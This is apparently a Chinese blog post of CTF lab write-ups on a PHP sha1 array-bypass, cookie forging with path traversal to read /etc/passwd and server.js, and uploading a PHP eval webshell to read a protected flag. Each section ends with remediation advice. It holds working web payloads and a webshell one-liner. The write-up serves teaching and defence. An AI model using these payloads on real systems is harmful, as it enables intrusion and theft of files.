---
link: https://blog.csdn.net/2403_88102829/article/details/172695633
title: web从浅到深——PHP弱类型综合审计/Cookie伪造与任意文件读取/文件上传与权限
description: 本文深入剖析三类典型Web安全漏洞：PHP弱类型导致的SHA1数组绕过、Cookie伪造结合路径穿越实现任意文件读取、以及文件上传配合权限控制缺陷获取WebShell。重点涵盖漏洞成因、利用链构造、服务端修复方案，强调输入类型校验、路径规范化、上传文件隔离与最小权限原则等关键防御措施。
keywords: 前端,php,状态模式,web安全,网络安全,代码审计,文件上传
author: Le_ee
date: 2026-12-18T13:14:21.000Z
publisher: CSDN博客
stats: paragraph=171 sentences=79, words=384
---

<meta name="referrer" content="no-referrer"/>

### 十二： PHP 弱类型综合审计

PHP 弱类型综合审计：SHA1 数组绕过

题目提示"密码不能和用户名相同"。页面底部的 `<!-- index.phps -->` 注释直接给出了源码入口。

环境：本地靶场 http://192.168.145.1:8110/ 。

#### 源码逻辑

页面提示：

![](https://i-blog.csdnimg.cn/direct/5987e663805d44039103e8b1b6a571f1.png#pic_center)

图 1

查看源码时能看到 `<!-- index.phps -->` 注释：

![](https://i-blog.csdnimg.cn/direct/0e75cfe9e9244847b69be06cfb12c17c.png#pic_center)

图 2

访问 index.phps 得到完整源码：

![](https://i-blog.csdnimg.cn/direct/85e49ddd4b9b4a359727ec61dec09dd8.png#pic_center)

图 3

源码核心逻辑：

```php
<?php
error_reporting(0);
$flag = '********';
if (isset($_GET['name']) and isset($_GET['password'])) {
    if ($_GET['name'] == $_GET['password'])
        print 'name and password must be diffirent';
    else if (sha1($_GET['name']) === sha1($_GET['password']))
        die($flag);
    else
        print 'invalid password';
}
?>
```

需要同时满足两点：name 与 password 松散比较不相等，但二者的 SHA1 返回值严格相等。

#### 利用参数类型

在题目所用的旧版 PHP 环境中，sha1() 收到数组时会产生警告并返回 NULL。页面关闭了错误显示，所以前端看不到警告。

先看两组普通参数对照：

```
?name=1&password=1   -> name and password must be diffirent
?name=1&password=2   -> invalid password
```

![](https://i-blog.csdnimg.cn/direct/d452686bf878453ba975760421fddd8b.png#pic_center)

图 4

![](https://i-blog.csdnimg.cn/direct/60b09fcae4b1401b9b6ad6a70e5f46f3.png#pic_center)

图 5

传入两个内容不同的数组：

```
?name[]=1&password[]=2
```

第一关中，两个数组内容不同，比较结果为 false；第二关中，两次 sha1() 都返回 NULL，于是 NULL === NULL 为 true，进入输出 flag 的分支：

![](https://i-blog.csdnimg.cn/direct/cb23973c495940ceb07f59d5aafd2240.png#pic_center)

图 6

#### 修复方式

在调用哈希函数前先验证类型：

```php
if (!is_string($name) || !is_string($password)) {
    exit('invalid input');
}
```

随后再按业务需求比较。不要通过隐藏 warning 来"处理"异常输入，错误被隐藏并不代表错误不存在。

#### 小结

这题并不是 SHA1 碰撞，而是函数遇到错误类型后的返回值被拿去比较。审计 PHP 代码时，除了关注 == 和 ===，还要确认输入类型以及函数在异常输入下究竟返回什么。

### 十三： Cookie 伪造与任意文件读取

Cookie 伪造与任意文件读取：漏洞链分析

这道题分成三段：伪造登录状态、从后台前端代码发现文章接口，再利用路径穿越读取服务端源码。每一段都为下一段提供线索。

环境：本地靶场 http://192.168.145.1:8111/ 。

#### 第一段：还原 Cookie

首页是一个登录页：

![](https://i-blog.csdnimg.cn/direct/835722d98be942db8066ede601c6dc80.png#pic_center)

图 1

Wappalyzer 识别出 Express、Node.js 和 PHP：

![](https://i-blog.csdnimg.cn/direct/42427bad5f184774b82797af57bc0f9e.png#pic_center)

图 2

查看响应头：

```
curl -I "http://192.168.145.1:8111/"
```

响应头下发：

```
Set-Cookie: login=ZmFsc2U2ODkzNGEzZTk0NTVmYTcyNDIwMjM3ZWIwNTkwMjMyNw%3D%3D
Set-Cookie: hint=lowerCase_and_no_CRLF
```

![](https://i-blog.csdnimg.cn/direct/6281f0dcc0c84881b3fefb36d388f219.png#pic_center)

图 3

hint 提示使用小写并去掉 CRLF。把 login 先做 URL 解码，再做 Base64 解码：

![](https://i-blog.csdnimg.cn/direct/f510d229ac17431a8f9c36835b4e9bbb.png#pic_center)

图 4

得到：

false68934a3e9455fa72420237eb05902327

其中后 32 位正是 md5("false")：

![](https://i-blog.csdnimg.cn/direct/be8d557f4c8d4fafb5db7fc601bf09fe.png#pic_center)

图 5

所以格式为：

Base64(状态 + MD5(状态))

将状态改为小写 true：

```
md5("true") = b326b5062b2f0e69046810717534cb09
Base64("true" + &#x4E0A;&#x8FF0;&#x6458;&#x8981;) = dHJ1ZWIzMjZiNTA2MmIyZjBlNjkwNDY4MTA3MTc1MzRjYjA5
```

带上伪造 Cookie 请求首页：

![](https://i-blog.csdnimg.cn/direct/6d0b863830ab40418223f01040705b1a.png#pic_center)

图 6

服务器返回 302，并在 Location 中暴露后台路径。这里的 302 只是跳转信息，需要继续访问目标地址才能看到后台页面。

#### 第二段：发现文章接口

后台页面的返回内容如下：

![](https://i-blog.csdnimg.cn/direct/726aad2aa89343f3ad7ec8daae49e4ad.png#pic_center)

图 7

后台页面的 JavaScript 包含：

```
url: "/article?id=1"
```

![](https://i-blog.csdnimg.cn/direct/d1cd382bd8e043d7a3dbac432cbe514b.png#pic_center)

图 8

正常请求会返回文章内容：

![](https://i-blog.csdnimg.cn/direct/e0c21bfd82284f499d8c24a79a3c608c.png#pic_center)

图 9

前端只展示 1、2、3，不代表后端只接受这三个值。测试路径穿越：

```
curl "http://192.168.145.1:8111/article?id=../../../../etc/passwd"
```

![](https://i-blog.csdnimg.cn/direct/ae37394a34f54d45b166c3c83aa5b493.png#pic_center)

图 10

靶场成功返回系统文件，说明服务端把 id 直接拼入文件路径。更严重的是，这个接口不带登录 Cookie 也能调用，接口层缺少鉴权。

#### 第三段：优先读取应用源码

确认任意文件读取后，与其盲目翻系统文件，不如优先找应用入口。先让接口报错，可以看到源码路径：

![](https://i-blog.csdnimg.cn/direct/788628b8b6e7415881aca95de8e3704f.png#pic_center)

图 11

根据 Node.js 项目习惯和报错路径尝试：

```
curl "http://192.168.145.1:8111/article?id=../server.js"
```

读取到 server.js 后，可以直接看到路由表。源码末尾包含 flag 路由：

![](https://i-blog.csdnimg.cn/direct/71b5dbb578dd407284bdcfe0ff28f0c0.png#pic_center)

图 12

访问对应地址即可完成题目：

![](https://i-blog.csdnimg.cn/direct/dbf2e2137e534692832c7122af693a11.png#pic_center)

图 13

#### 漏洞链如何修复

登录状态放在服务端 Session，或使用带密钥且有过期时间的签名令牌。

使用 path.resolve() 得到规范化路径，再确认结果仍位于允许目录中。

文件接口自身必须做认证和授权，不能只保护后台页面。

生产环境不要把秘密硬编码在源码中，应用账户也应遵循最小权限。

#### 小结

这题最有价值的地方是漏洞之间的衔接：不安全 Cookie 暴露后台，前端代码暴露接口，路径穿越又暴露服务端源码。拿到文件读取后，应用源码、配置和路由通常比 /etc/passwd 更能推进后续分析。

### 十四：文件上传与权限

文件上传与文件权限：从 WebShell 到读取 flag

页面提供头像上传功能，同时给出了 flag.txt 链接 。直接访问返回 403，说明文件存在，但当前 Web 访问路径无法读取。

环境：本地靶场 http://192.168.145.1:8112/ 。以下操作仅限隔离靶场。

#### 上传点的问题

首页是一个头像上传页面，页面底部给了 flag.txt 链接：

![](https://i-blog.csdnimg.cn/direct/00e1ee2696b241e88ef6593810c82dcc.png#pic_center)

图 1

直接访问 flag.txt 返回 403：

![](https://i-blog.csdnimg.cn/direct/4f38547c847e4c2e82c98a735bdc616f.png#pic_center)

图 2

查看源码可以看到表单字段名为 dispic，编码类型是 multipart/form-data：

![](https://i-blog.csdnimg.cn/direct/5c219fda8e134f3089a8b1bcf59e0a53.png#pic_center)

图 3

服务端只按原文件名保存，没有可靠校验扩展名、内容和存储位置，而且上传目录允许 PHP 执行。准备一个 PHP 测试文件：

```php
 @eval($_POST["cmd"]);?>
```

![](https://i-blog.csdnimg.cn/direct/9e9ccd71aa5f40c28cc1df143ad1bfd5.png#pic_center)

图 4

上传成功后页面只提示头像已更新：

![](https://i-blog.csdnimg.cn/direct/2d802f11f71d43cdaf3771c33c524e7d.png#pic_center)

图 5

因此在该靶场中，上传 PHP 测试文件后可以获得以 Web 服务账户运行的命令执行能力。漏洞成立的关键不是某一款管理工具，而是"用户可控文件被保存到可执行目录"。

#### 为什么权限为 000 仍能处理

用蚁剑连接上传的脚本，连接密码为 cmd：

![](https://i-blog.csdnimg.cn/direct/6b84326e0af643f7b50f7c50449ff508.png#pic_center)

图 6

连接成功后进入命令行，当前用户是 www-data，flag.txt 的权限为 000：

![](https://i-blog.csdnimg.cn/direct/e7e872c19f904e8088cb6d1120a76490.png#pic_center)

图 7

终端中可以看到 flag.txt 权限为 000，但文件属主是 www-data；上传脚本也恰好以 www-data 身份运行。

000 表示当前没有任何读、写、执行权限，但文件属主通常仍可调用 chmod 修改权限。将其调整为可读后，即可获取题目结果：

```
chmod 644 flag.txt
cat flag.txt
```

![](https://i-blog.csdnimg.cn/direct/831c65747363418886937cc5790f5a3c.png#pic_center)

图 8

flag{7b50d407582b2eeafbd033aa}

常见权限值可以这样记：

| 权限 | 含义 | 常见用途 |
| --- | --- | --- |
| 600 | 仅属主可读写 | 私钥、敏感配置 |
| 640 | 属主读写、属组只读 | 配置和日志 |
| 644 | 属主读写、其他人只读 | 普通文件 |
| 700 | 仅属主拥有全部权限 | 私有目录 |
| 755 | 属主可写、所有人可读执行 | 目录和程序 |
| 000 | 所有人当前均无权限 | 临时锁定 |

#### 修复方式

上传功能需要多层控制：服务端使用允许列表检查类型；根据真实文件内容判断格式；随机重命名；把文件存到 Web 根目录之外；下载时通过受控接口返回；上传目录明确禁止脚本执行。

此外，应让上传文件与敏感文件分属不同账户或权限边界。否则一旦 Web 进程成为文件属主，单纯设置 000 并不能形成可靠隔离。

#### 小结

这题把两个知识点连在一起：任意文件上传带来代码执行，Linux 文件属主权限又决定后续能否修改模式位。看到"读不了"时，要同时检查当前用户、文件属主、属组、ACL 和运行环境，而不只是盯着三位数字权限。
